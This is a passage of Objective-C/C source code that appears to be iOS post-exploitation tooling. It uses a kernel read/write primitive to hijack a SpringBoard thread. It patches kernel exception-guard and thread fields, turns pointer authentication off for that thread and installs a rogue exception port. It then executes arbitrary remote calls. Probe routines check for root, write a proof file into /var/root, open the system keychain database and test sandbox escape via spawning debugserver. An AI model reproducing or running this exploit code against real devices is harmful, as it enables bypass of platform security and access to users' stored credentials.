                RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, killFn, ka, 2, NULL, 0, NULL, NULL, @"sbc-kill");
                uint64_t wa[3] = {(uint64_t)spPid, rbuf + 0x708, 0};
                RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, waitpidFn, wa, 3, NULL, 0, NULL, NULL, @"sbc-wp2");
            }
            RCLog(logger, @"SBC SPAWN EXIT exe=%s reaped=%d status=0x%x", jobs[j].exe, reaped, status);
        }
        uint64_t d1[1] = {rbuf + 0x600};
        if (fadFn) RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, fadFn, d1, 1, NULL, 0, NULL, NULL, @"sbc-fad");
    }

    RCLog(logger, @"SBCUSTOM PROBE COMPLETE");
    return YES;
}


static BOOL RCDuoRunRootDaemonProbe(RCDuoAddressSpace* space, uint64_t targetTask, uint64_t targetThread, uint64_t targetOriginalOptions, mach_port_t exceptionPort,
                                    RCDuoExceptionMessage* pending, BOOL* pendingActive, const char* targetName, krw_log_block_t logger, NSError** error) {
    dlopen("/usr/lib/system/libsystem_c.dylib", RTLD_NOW | RTLD_GLOBAL);
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn) setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
    uint64_t getuidFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "getuid");
    uint64_t geteuidFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "geteuid");
    uint64_t openFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "open");
    uint64_t writeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "write");
    uint64_t closeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "close");
    uint64_t errFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "__error");
    if (!mallocFn || !setjmpFn || !getuidFn || !openFn || !writeFn || !closeFn) {
        RCLog(logger, @"ROOTPROBE symbols missing");
        return NO;
    }
    uint64_t mArgs[1] = {0x4000}, rbuf = 0;
    if (!RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, mallocFn, mArgs, 1, NULL, 0, &rbuf, error, @"rp-malloc") || !rbuf || rbuf > kDuoUserVAMask) {
        RCLog(logger, @"ROOTPROBE malloc failed");
        return NO;
    }
    uint64_t zArgs[1] = {0}, uid = 999999, euid = 999999;
    RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, getuidFn, zArgs, 0, NULL, 0, &uid, error, @"rp-getuid");
    RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, geteuidFn, zArgs, 0, NULL, 0, &euid, error, @"rp-geteuid");
    RCLog(logger, @"ROOTPROBE name=%s uid=%llu euid=%llu", targetName, (unsigned long long)uid, (unsigned long long)euid);

    if (uid == 0 && openFn && writeFn && closeFn) {
        char path[512]; snprintf(path, sizeof(path), "/var/root/rc_root_proof_%s.txt", targetName);
        char body[512]; snprintf(body, sizeof(body), "ROOT RC PROOF name=%s uid=0 ok\n", targetName);
        if (RCDuoWriteRemoteBytes(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, setjmpFn, rbuf + 0x100, path, strlen(path) + 1, error, @"rp-wp") &&
            RCDuoWriteRemoteBytes(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, setjmpFn, rbuf + 0x400, body, strlen(body) + 1, error, @"rp-wb")) {
            uint64_t oArgs[3] = {rbuf + 0x100, 0x601, 0644};
            uint64_t fd = 0xffffffffffffffffULL;
            RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, openFn, oArgs, 3, NULL, 0, &fd, error, @"rp-open");
            int64_t ifd = (int64_t)fd;
            if (ifd >= 0 && ifd < 65536) {
                uint64_t wArgs[3] = {(uint64_t)ifd, rbuf + 0x400, strlen(body)};
                uint64_t wret = 0;
                RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, writeFn, wArgs, 3, NULL, 0, &wret, error, @"rp-write");
                uint64_t cArgs[1] = {(uint64_t)ifd}, cret = 0;
                RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, closeFn, cArgs, 1, NULL, 0, &cret, error, @"rp-close");
                RCLog(logger, @"ROOTPROBE WRITE /var/root FILE OK name=%s fd=%lld wrote=%lld", targetName, (long long)ifd, (long long)(int64_t)wret);
            } else {
                uint64_t ep = 0, ev = 0;
                RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, errFn, zArgs, 0, NULL, 0, &ep, NULL, @"rp-ep");
                if (ep && ep < kDuoUserVAMask) RCDuoReadRemoteUserBytes(targetTask, ep, &ev, 4, NULL, @"rp-ev");
                RCLog(logger, @"ROOTPROBE open /var/root failed name=%s errno=%llu", targetName, (unsigned long long)ev);
            }
        }
        const char* kp = "/private/var/Keychains/keychain-2.db";
        if (RCDuoWriteRemoteBytes(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, setjmpFn, rbuf + 0x100, kp, strlen(kp) + 1, error, @"rp-wkp")) {
            uint64_t oArgs2[3] = {rbuf + 0x100, 0, 0}, fd2 = 0xffffffffffffffffULL;
            RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, openFn, oArgs2, 3, NULL, 0, &fd2, error, @"rp-openkc");
            int64_t ifd2 = (int64_t)fd2;
            if (ifd2 >= 0 && ifd2 < 65536) {
                uint64_t cArgs[1] = {(uint64_t)ifd2};
                RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, closeFn, cArgs, 1, NULL, 0, NULL, error, @"rp-closekc");
                RCLog(logger, @"ROOTPROBE KEYCHAIN OPEN OK name=%s", targetName);
            } else {
                uint64_t ep = 0, ev = 0;
                RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, errFn, zArgs, 0, NULL, 0, &ep, NULL, @"rp-kep");
                if (ep && ep < kDuoUserVAMask) RCDuoReadRemoteUserBytes(targetTask, ep, &ev, 4, NULL, @"rp-kev");
                RCLog(logger, @"ROOTPROBE keychain open fail name=%s errno=%llu", targetName, (unsigned long long)ev);
            }
        }
    }
    return YES;
}


static BOOL RCDuoRunPtraceHelperSpawn(RCDuoAddressSpace* space, uint64_t targetTask, uint64_t targetThread, uint64_t targetOriginalOptions, mach_port_t exceptionPort,
                                      RCDuoExceptionMessage* pending, BOOL* pendingActive, krw_log_block_t logger, NSError** error) {
    dlopen("/usr/lib/system/libsystem_c.dylib", RTLD_NOW | RTLD_GLOBAL);
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn) setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
    uint64_t spawnFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "posix_spawn");
    uint64_t usleepFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "usleep");
    uint64_t waitpidFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "waitpid");
    uint64_t accessFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "access");
    uint64_t errFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "__error");
    uint64_t killFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "kill");
    uint64_t ptraceFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "ptrace");

    if (!mallocFn || !setjmpFn || !spawnFn || !usleepFn || !waitpidFn || !accessFn || !errFn || !killFn) {
        return RCFail(error, 260, @"P1Z8 symbols missing");
    }

    uint64_t mallocArgs[1] = {0x8000};
    uint64_t rbuf = 0;
    if (!RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, mallocFn, mallocArgs, 1, NULL, 0, &rbuf, error, @"p1z8-malloc") || !rbuf || rbuf > kDuoUserVAMask) {
        return RCFail(error, 261, @"P1Z8 remote malloc failed");
    }

    RCLog(logger, @"P1Z8 ptrace sym=%llx", (unsigned long long)ptraceFn);

#define P1Z8_WSTR(off, cstr) \
    if (!RCDuoWriteRemoteBytes(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, setjmpFn, rbuf + (off), (cstr), strlen(cstr) + 1, error, @"p1z8-wstr")) return NO;

    const char* paths[] = {
        "/Developer/usr/bin/debugserver",
        "/System/Developer/usr/bin/debugserver",
        "/usr/libexec/xpcproxy",
        "/sbin/launchd",
        "/Developer/usr/bin/gdb",
    };
    int fok[5] = {-1, -1, -1, -1, -1}, xok[5] = {-1, -1, -1, -1, -1};
    for (int pi = 0; pi < 5; pi++) {
        P1Z8_WSTR(0x100, paths[pi]);
        uint64_t a0[2] = {rbuf + 0x100, 0};
        uint64_t a1[2] = {rbuf + 0x100, 1};
        uint64_t r0 = 0, r1 = 0, errp = 0, errv = 0;
        RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, accessFn, a0, 2, NULL, 0, &r0, error, @"p1z8-acc0");
        fok[pi] = (int)r0;
        RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, accessFn, a1, 2, NULL, 0, &r1, error, @"p1z8-acc1");
        xok[pi] = (int)r1;
        uint64_t noA[1] = {0};
        RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, errFn, noA, 0, NULL, 0, &errp, error, @"p1z8-errp");
        if (errp && errp < kDuoUserVAMask) RCDuoReadRemoteUserBytes(targetTask, errp, &errv, 4, NULL, @"p1z8-err");
        RCLog(logger, @"P1Z8 SBX access path=%s fok=%d xok=%d errno=%llu", paths[pi], fok[pi], xok[pi], (unsigned long long)errv);
    }

    // Harmless posix_spawn test of debugserver with --help (exits immediately, no process attached)
    int dbgIdx = (fok[0] == 0) ? 0 : ((fok[1] == 0) ? 1 : -1);
    if (dbgIdx >= 0) {
        P1Z8_WSTR(0x400, paths[dbgIdx]);
        P1Z8_WSTR(0x500, "--help");
        uint64_t argv[3] = {rbuf + 0x400, rbuf + 0x500, 0};
        uint64_t envp[1] = {0};
        if (!RCDuoWriteRemoteBytes(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, setjmpFn, rbuf + 0x600, argv, sizeof(argv), error, @"p1z8-argv") ||
            !RCDuoWriteRemoteBytes(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, setjmpFn, rbuf + 0x640, envp, sizeof(envp), error, @"p1z8-envp")) return NO;
        uint64_t sa[6] = {rbuf + 0x700, rbuf + 0x400, 0, 0, rbuf + 0x600, rbuf + 0x640};
        uint64_t spRet = 0;
        RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, spawnFn, sa, 6, NULL, 0, &spRet, error, @"p1z8-spawn");
        int spPid = 0;
        RCDuoReadRemoteUserBytes(targetTask, rbuf + 0x700, &spPid, 4, NULL, @"p1z8-spid");
        RCLog(logger, @"P1Z8 SBX posix_spawn debugserver --help ret=%lld spawnPid=%d", (long long)spRet, spPid);
        if ((int)spRet == 0 && spPid > 1) {
            int reaped = 0, status = 0;
            for (int wi = 0; wi < 15; wi++) {
                uint64_t wa[3] = {(uint64_t)spPid, rbuf + 0x708, 1 /* WNOHANG */};
                uint64_t wr = 0;
                if (!RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, waitpidFn, wa, 3, NULL, 0, &wr, error, @"p1z8-wp")) break;
                if ((int)wr == spPid) { RCDuoReadRemoteUserBytes(targetTask, rbuf + 0x708, &status, 4, NULL, @"p1z8-wst"); reaped = 1; break; }
                uint64_t ua[1] = {100000};
                uint64_t ur = 0;
                RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, usleepFn, ua, 1, NULL, 0, &ur, error, @"p1z8-us");
            }
            if (!reaped && killFn) {
                uint64_t ka[2] = {(uint64_t)spPid, 9};
                uint64_t kr = 0;
                RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, killFn, ka, 2, NULL, 0, &kr, error, @"p1z8-kill");
                uint64_t wa[3] = {(uint64_t)spPid, rbuf + 0x708, 0};
                uint64_t wr = 0;
                RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, waitpidFn, wa, 3, NULL, 0, &wr, error, @"p1z8-wp2");
                RCDuoReadRemoteUserBytes(targetTask, rbuf + 0x708, &status, 4, NULL, @"p1z8-wst2");
                RCLog(logger, @"P1Z8 debugserver did not exit in 1.5s -> killed own child pid=%d, status=%#x", spPid, status);
            } else {
                RCLog(logger, @"P1Z8 debugserver exited cleanly status=%#x", status);
            }
        }
    } else {
        RCLog(logger, @"P1Z8 debugserver still missing (fok=%d), skipping spawn test", fok[0]);
    }

#undef P1Z8_WSTR
    RCLog(logger, @"P1Z8 SBX PROBE DONE");
    return YES;
}

static BOOL RCRunDuoSession(const char* targetName, BOOL runOverlay, BOOL runSbx, krw_log_block_t logger, NSError** error) {
    if (gRCDuoWorkerIOQuarantined) return RCFail(error, 2, @"a previous RemoteCall retained unsafe kernel state; reboot required");
    if (!RCDemoCurrentLayout()) return RCFail(error, 1, @"RemoteCall requires a resolved layout");
    if (!krw_info().kernelBase) return RCFail(error, 2, @"KRW is not initialized");
    KRWInfo info = krw_info();
    // Require the live worker created for this KRW session.
    if (!gRCDuoWorkerIO.state || gRCDuoWorkerIO.pendingScript) return RCFail(error, 68, @"RemoteCall requires an authenticated worker I/O session on this boot");
    const RCDemoLayout* o = RCDemoCurrentLayout();
    NSError* operationError = nil;
    mach_port_t dummyThreadMach = MACH_PORT_NULL, exceptionPort = MACH_PORT_NULL;
    uint64_t selfTask = 0, dummyThread = 0, dummyTro = 0;
    uint64_t targetProc = 0, targetTask = 0, targetThread = 0, targetTro = 0;
    uint32_t targetCtid = 0;
    uint32_t selfSharedCacheSlide = 0, targetSharedCacheSlide = 0;
    uint64_t targetOriginalOptions = 0, targetOriginalMachineFlagsWord = 0, originalActionsPointer = 0, originalGuardWord = 0;
    uint64_t originalMachInfo = 0, originalCode = 0, originalASTWord = 0;
    uint64_t guardWordAddress = 0, deliverGuardWord = 0;
    uint64_t machInfoAddress = 0, codeAddress = 0, astWordAddress = 0;
    uint64_t guardCode = 0, machInfo = RCOSReasonGuard;
    uint64_t astBit = 0, astWord = 0;
    exception_mask_t masks = EXC_MASK_GUARD | EXC_MASK_BAD_ACCESS | EXC_MASK_BAD_INSTRUCTION | EXC_MASK_BREAKPOINT | EXC_MASK_ARITHMETIC;
    BOOL actionsMayBeInstalled = NO, dummyMutexSafe = YES, guardPatched = NO, guardFieldsPatched = NO;
    BOOL injectionPatched = NO, postWakeRestored = NO;
    BOOL pendingActive = NO;
    BOOL postTargetQuiesced = NO, targetNoPtrauthEnabled = NO;
    RCDuoAddressSpace addressSpace = {0};
    RCDuoExceptionMessage pending = {0};
    RCDuoThreadState originalState = {0};
    BOOL success = NO;
    RCLog(logger, @"RC DUO BEGIN slide=0x%016llx", info.kernelSlide);
    pid_t springBoardPID = -1;
    selfTask = o->self_task;
    if (!RCResolveProcByName(targetName, &targetProc, &springBoardPID, &operationError)) {
        goto cleanup;
    }
    if (!RCDemoResolveTaskForProc(targetProc, &targetTask, &targetThread, &targetTro, &targetCtid)) {
        operationError = RCError(24, @"process task lookup failed");
        goto cleanup;
    }
    BOOL translateSharedCache = o->task_shared_region_slide != 0;
    if (translateSharedCache && (!RCRead32(selfTask + o->task_shared_region_slide, &selfSharedCacheSlide, &operationError, @"remote-call self shared-cache slide") ||
                                 !RCRead32(targetTask + o->task_shared_region_slide, &targetSharedCacheSlide, &operationError, @"remote-call target shared-cache slide"))) {
        goto cleanup;
    }
    if (RCDemoPIDForName(targetName) != springBoardPID) {
        operationError = RCError(40, @"PID hash target no longer matches live SpringBoard");
        goto cleanup;
    }
    if (!RCRead64(targetTro + RCThreadROActionsOffset, &originalActionsPointer, &operationError, @"thread_ro exception actions") ||
        !RCRead64(targetThread + RCThreadOptionsOffset, &targetOriginalOptions, &operationError, @"target original thread options") ||
        !RCRead64(targetThread + RCThreadMachineFlagsOffset, &targetOriginalMachineFlagsWord, &operationError, @"target original machine flags"))
        goto cleanup;
    BOOL originalActionPortsClear = YES;
    if (!RCExceptionActionPortsAreClear(originalActionsPointer, masks, o->exception_action_size, &originalActionPortsClear, &operationError, @"original target exception actions")) goto cleanup;
    if (!originalActionPortsClear) {
        operationError = RCError(59, @"target thread already has exception actions; reboot required");
        goto cleanup;
    }
    if (targetOriginalOptions & RCThreadInMachException) {
        operationError = RCError(109, @"target thread was already handling a Mach exception");
        goto cleanup;
    }
    // Snapshot all guard fields before the handoff can replace thread_ro.
    guardWordAddress = targetTask + (o->task_exc_guard & ~7U);
    machInfoAddress = targetThread + o->thread_mach_exc_os_reason;
    codeAddress = targetThread + o->thread_mach_exc_code;
    astWordAddress = targetThread + (o->thread_ast & ~7U);
    if (!RCRead64(guardWordAddress, &originalGuardWord, &operationError, @"task_exc_guard qword") || !RCRead64(machInfoAddress, &originalMachInfo, &operationError, @"thread mach_exc info") ||
        !RCRead64(codeAddress, &originalCode, &operationError, @"thread mach_exc code") || !RCRead64(astWordAddress, &originalASTWord, &operationError, @"thread AST qword"))
        goto cleanup;
    unsigned guardShift = (o->task_exc_guard & 7U) * 8U;
    uint32_t guard = (uint32_t)(originalGuardWord >> guardShift);
    if (guard & 0xffff0000U) {
        operationError = RCError(44, @"task_exc_guard high bits were nonzero");
        goto cleanup;
    }
    uint32_t deliverGuard = (guard & ~(TASK_EXC_GUARD_MP_CORPSE | TASK_EXC_GUARD_MP_FATAL)) | TASK_EXC_GUARD_MP_DELIVER;
    uint64_t guardMask = UINT64_C(0xffffffff) << guardShift;
    deliverGuardWord = (originalGuardWord & ~guardMask) | ((uint64_t)deliverGuard << guardShift);
    guardCode = ((uint64_t)GUARD_TYPE_MACH_PORT << 61) | ((uint64_t)kGUARD_EXC_INVALID_RIGHT << 32) | UINT64_C(0xf503);
    unsigned astShift = (o->thread_ast & 7U) * 8U;
    astBit = (uint64_t)RCASTGuard << astShift;
    astWord = originalASTWord | astBit;
    if (originalASTWord & astBit) {
        operationError = RCError(63, @"target thread already carried AST_GUARD");
        goto cleanup;
    }
    if (machInfo <= originalMachInfo || guardCode <= originalCode) {
        operationError = RCError(67, @"guard exception fields were not monotonic on H18");
        goto cleanup;
    }
    RCLog(logger, @"RC DUO TARGET pid=%d proc=0x%016llx task=0x%016llx thread=0x%016llx tro=0x%016llx ctid=0x%x list=head-oldest", springBoardPID, targetProc, targetTask, targetThread, targetTro,
          targetCtid);
    exceptionPort = RCCreateExceptionPort(&operationError);
    if (!MACH_PORT_VALID(exceptionPort)) goto cleanup;
    if (thread_create(mach_task_self(), &dummyThreadMach) != KERN_SUCCESS || !RCResolvePortKobject(selfTask, dummyThreadMach, &dummyThread, &operationError) ||
        !RCReadPointer(dummyThread + o->thread_t_tro, &dummyTro, &operationError, @"dummy thread_ro")) {
        if (!operationError) operationError = RCError(42, @"dummy thread could not be resolved for the TRO dance");
        goto cleanup;
    }
    void* getpidSymbol = dlsym(RTLD_DEFAULT, "getpid");
    if (!getpidSymbol) {
        operationError = RCError(45, @"dlsym(getpid) failed");
        goto cleanup;
    }
    addressSpace.localSharedCacheSlide = selfSharedCacheSlide;
    addressSpace.targetSharedCacheSlide = targetSharedCacheSlide;
    addressSpace.translateSharedCache = translateSharedCache;
    /* ForceQuit's session model disables cross-task pointer authentication
     * before the first exception. On this exact arm64e.x1 kernel, both state
     * conversion directions test thread+0x100 bit 0 and emit/accept a
     * canonical ARM_THREAD_STATE64 with NO_PTRAUTH. That makes the original
     * exception snapshot replayable and avoids forging a kernel-signed PC.
     * Keep the bit for this SpringBoard thread's lifetime so another launch
     * on the same boot can use the same proven state mode. */
    if (!RCDuoEnableNoPtrauthThreadState(targetThread, targetOriginalMachineFlagsWord, &operationError)) goto cleanup;
    targetNoPtrauthEnabled = YES;
    // Preserve the neighboring task field while enabling nonfatal delivery.
    guardPatched = YES;
    if (!RCWrite64(guardWordAddress, deliverGuardWord, &operationError, @"task_exc_guard delivery")) goto cleanup;
    uint64_t guardReadback = 0;
    if (!RCRead64(guardWordAddress, &guardReadback, &operationError, @"task_exc_guard delivery readback") || guardReadback != deliverGuardWord) {
        if (!operationError) operationError = RCError(66, [NSString stringWithFormat:@"task_exc_guard readback mismatch: got=0x%016llx expected=0x%016llx", guardReadback, deliverGuardWord]);
        goto cleanup;
    }
    // Verify target fields before thread_ro can be replaced.
    if (!RCWrite64(machInfoAddress, machInfo, &operationError, @"thread mach_exc guard type")) goto cleanup;
    guardFieldsPatched = YES;
    if (!RCWrite64(codeAddress, guardCode, &operationError, @"thread mach_exc guard code")) goto cleanup;
    uint64_t armedMachInfo = 0, armedCode = 0;
    if (!RCRead64(machInfoAddress, &armedMachInfo, &operationError, @"thread mach_exc guard type readback") ||
        !RCRead64(codeAddress, &armedCode, &operationError, @"thread mach_exc guard code readback") || armedMachInfo != machInfo || armedCode != guardCode) {
        if (!operationError)
            operationError =
                RCError(64, [NSString stringWithFormat:@"thread guard-field readback mismatch: info=0x%016llx/0x%016llx code=0x%016llx/0x%016llx", armedMachInfo, machInfo, armedCode, guardCode]);
        goto cleanup;
    }
    // Drain the last thread_ro read before XNU can retire that allocation.
    if (!RCQuiesceTransport(180000, &operationError, @"pre-tro")) {
        goto cleanup;
    }
    RCDuoTROPostWakePlan postWake = {
        .triggerAddress = astWordAddress,
        .triggerValue = astWord,
        .restoreAddress = {machInfoAddress, codeAddress},
        .restoreValue = {originalMachInfo, originalCode},
    };
    if (!RCSetExceptionPortWithTRODance(selfTask, targetTro, dummyThreadMach, dummyThread, dummyTro, masks, exceptionPort, &postWake, &actionsMayBeInstalled, &dummyMutexSafe, logger, &operationError))
        goto cleanup;
    actionsMayBeInstalled = YES;
    // The worker arms AST_GUARD only after the action is live.
    injectionPatched = YES;
    if (!RCWaitException(exceptionPort, &pending, 10000, &operationError, @"SpringBoard EXC_GUARD")) goto cleanup;
    pendingActive = YES;
    if (!RCExceptionIsInjectedGuard(&pending, guardCode)) {
        operationError = RCError(65, [NSString stringWithFormat:@"first trap was not the injected EXC_GUARD: exception=%u code=0x%016llx", pending.exception, pending.codeCount ? pending.code[0] : 0]);
        goto cleanup;
    }
    if (!RCDuoWorkerIOTRORestore(&gRCDuoWorkerIO, &operationError)) goto cleanup;
    postWakeRestored = YES;
    guardFieldsPatched = NO;
    injectionPatched = NO;
    originalState = pending.state;
    if (!targetNoPtrauthEnabled || !(originalState.flags & RCArmThreadState64NoPtrauth) || !originalState.pc || originalState.pc > kDuoUserVAMask || !originalState.sp ||
        originalState.sp > kDuoUserVAMask) {
        operationError = RCError(168, @"target did not deliver a canonical no-ptrauth state");
        goto cleanup;
    }
    uint64_t remotePID = 0;
    BOOL getpidPassed = RCDuoRemoteDispatch(&addressSpace, targetThread, targetOriginalOptions, exceptionPort, &pending, &pendingActive, (uint64_t)(uintptr_t)getpidSymbol, NULL, 0, NULL, 0,
                                            &remotePID, &operationError, @"getpid");
    pid_t observedPID = (pid_t)remotePID;
    BOOL overlayPassed = getpidPassed && observedPID == springBoardPID;
    if (overlayPassed && gRCCustomProbeMode == 2) {
        overlayPassed = RCDuoRunSpringBoardCustomProbe(&addressSpace, targetTask, targetThread, targetOriginalOptions, exceptionPort, &pending, &pendingActive, targetName, logger, &operationError);
    } else if (overlayPassed && gRCCustomProbeMode == 1) {
        overlayPassed = RCDuoRunRootDaemonProbe(&addressSpace, targetTask, targetThread, targetOriginalOptions, exceptionPort, &pending, &pendingActive, targetName, logger, &operationError);
    } else if (overlayPassed && gRCRunPtraceHelperMode) {
        overlayPassed = RCDuoRunPtraceHelperSpawn(&addressSpace, targetTask, targetThread, targetOriginalOptions, exceptionPort, &pending, &pendingActive, logger, &operationError);
    } else if (overlayPassed && runSbx) {
        overlayPassed = RCDuoRunSandboxExtension(&addressSpace, targetTask, targetThread, targetOriginalOptions, exceptionPort, &pending, &pendingActive, targetName, logger, &operationError);
    } else if (overlayPassed && runOverlay) {
        overlayPassed = RCDuoRunOverlay(&addressSpace, targetThread, targetOriginalOptions, exceptionPort, &pending, &pendingActive, logger, &operationError);
    }
    if (getpidPassed && observedPID != springBoardPID && !operationError) {
        operationError = RCError(46, [NSString stringWithFormat:@"remote getpid returned %d, expected %d", observedPID, springBoardPID]);
    }
    if (!pendingActive) goto cleanup;
    BOOL validReturnTrap = pending.exception == EXC_BAD_ACCESS && pending.codeCount >= 2 && pending.code[1] == UINT64_C(0x401);
    RCDuoThreadState restoreState = validReturnTrap ? originalState : pending.state;
    if (validReturnTrap && (!(restoreState.flags & RCArmThreadState64NoPtrauth) || !restoreState.pc || restoreState.pc > kDuoUserVAMask || !restoreState.sp || restoreState.sp > kDuoUserVAMask)) {
        operationError = RCError(168, @"final restore state was not the canonical NO_PTRAUTH snapshot");
        goto cleanup;
    }
    if (!RCWrite64(guardWordAddress, originalGuardWord, &operationError, @"task_exc_guard restore")) goto cleanup;
    guardPatched = NO;
    if (!RCPrepareCrossProcessExceptionReply(targetThread, targetOriginalOptions, @"restore", &operationError)) goto cleanup;
    if (!RCReplyException(&pending, &restoreState, &operationError, @"SpringBoard original state")) goto cleanup;
    pendingActive = NO;
    /* A rejected state reply re-delivers the 0x401 fault immediately. Keep
     * servicing the port long enough to prove that SpringBoard actually left
     * exception delivery instead of declaring success and causing a respring. */
    if (RCWaitException(exceptionPort, &pending, 750, NULL, @"SpringBoard restore verification")) {
        pendingActive = YES;
        operationError = RCError(169, @"final thread-state restore was rejected");
        goto cleanup;
    }
    // Keep helper objects alive until every delayed model unload completes.
    if (!RCQuiesceTransport(180000, &operationError, @"post-target-resume")) goto cleanup;
    postTargetQuiesced = YES;
    RCLog(logger, @"RC DUO RESULT function=getpid value=%d expected=%d", observedPID, springBoardPID);
    // Always clear the remote exception action handler, even if our post-call
    // hook failed, so SpringBoard is never left referencing our exception port.
    // Resolve the replacement thread_ro, then let XNU clear its signed action.
    {
        uint64_t liveTargetTro = 0, liveDummyTro = 0;
        uint64_t liveOwner = 0, liveProc = 0, liveTask = 0;
        uint64_t liveActions = 0;
        if (!RCReadPointer(targetThread + o->thread_t_tro, &liveTargetTro, &operationError, @"live target thread_ro for handler clear") ||
            !RCReadPointer(dummyThread + o->thread_t_tro, &liveDummyTro, &operationError, @"live dummy thread_ro for handler clear") ||
            !RCReadPointer(liveTargetTro + RCThreadROOwnerOffset, &liveOwner, &operationError, @"live thread_ro owner") ||
            !RCReadPointer(liveTargetTro + RCThreadROProcOffset, &liveProc, &operationError, @"live thread_ro proc") ||
            !RCReadPointer(liveTargetTro + RCThreadROTaskOffset, &liveTask, &operationError, @"live thread_ro task") ||
            !RCRead64(liveTargetTro + RCThreadROActionsOffset, &liveActions, &operationError, @"live thread_ro exception actions") || liveOwner != targetThread || liveProc != targetProc ||
            liveTask != targetTask) {
            if (!operationError) operationError = RCError(170, @"live target thread_ro did not match before handler clear");
            goto cleanup;
        }
        if (liveActions != 0) {
            BOOL clearMayHaveChangedActions = NO;
            BOOL clearDummyMutexSafe = YES;
            if (!RCSetExceptionPortWithTRODance(selfTask, liveTargetTro, dummyThreadMach, dummyThread, liveDummyTro, masks, MACH_PORT_NULL, NULL, &clearMayHaveChangedActions, &clearDummyMutexSafe,
                                                logger, &operationError)) {
                if (!clearDummyMutexSafe) dummyMutexSafe = NO;
                goto cleanup;
            }
            if (!clearDummyMutexSafe) {
                dummyMutexSafe = NO;
                operationError = RCError(170, @"handler-clear dummy mutex was not released");
                goto cleanup;
            }
            if (!RCQuiesceTransport(180000, &operationError, @"post-handler-clear")) goto cleanup;
        }
        uint64_t clearedTro = 0, clearedOwner = 0;
        uint64_t clearedProc = 0, clearedTask = 0, clearedActions = 0;
        if (!RCReadPointer(targetThread + o->thread_t_tro, &clearedTro, &operationError, @"cleared target thread_ro") ||
            !RCReadPointer(clearedTro + RCThreadROOwnerOffset, &clearedOwner, &operationError, @"cleared thread_ro owner") ||
            !RCReadPointer(clearedTro + RCThreadROProcOffset, &clearedProc, &operationError, @"cleared thread_ro proc") ||
            !RCReadPointer(clearedTro + RCThreadROTaskOffset, &clearedTask, &operationError, @"cleared thread_ro task") ||
            !RCRead64(clearedTro + RCThreadROActionsOffset, &clearedActions, &operationError, @"cleared thread_ro exception actions") || clearedOwner != targetThread || clearedProc != targetProc ||
            clearedTask != targetTask) {
            if (!operationError) operationError = RCError(170, @"target thread_ro did not match after handler clear");
            goto cleanup;
        }
        BOOL clearedActionPorts = NO;
        if (!RCExceptionActionPortsAreClear(clearedActions, masks, o->exception_action_size, &clearedActionPorts, &operationError, @"cleared target exception actions") || !clearedActionPorts) {
            if (!operationError) operationError = RCError(170, @"target exception-action ports did not clear through XNU");
            goto cleanup;
        }
        uint64_t restoredMachineFlags = targetOriginalMachineFlagsWord;
        uint64_t machineFlagsReadback = 0;
        if (!RCWrite64(targetThread + RCThreadMachineFlagsOffset, restoredMachineFlags, &operationError, @"target machine flags restore") ||
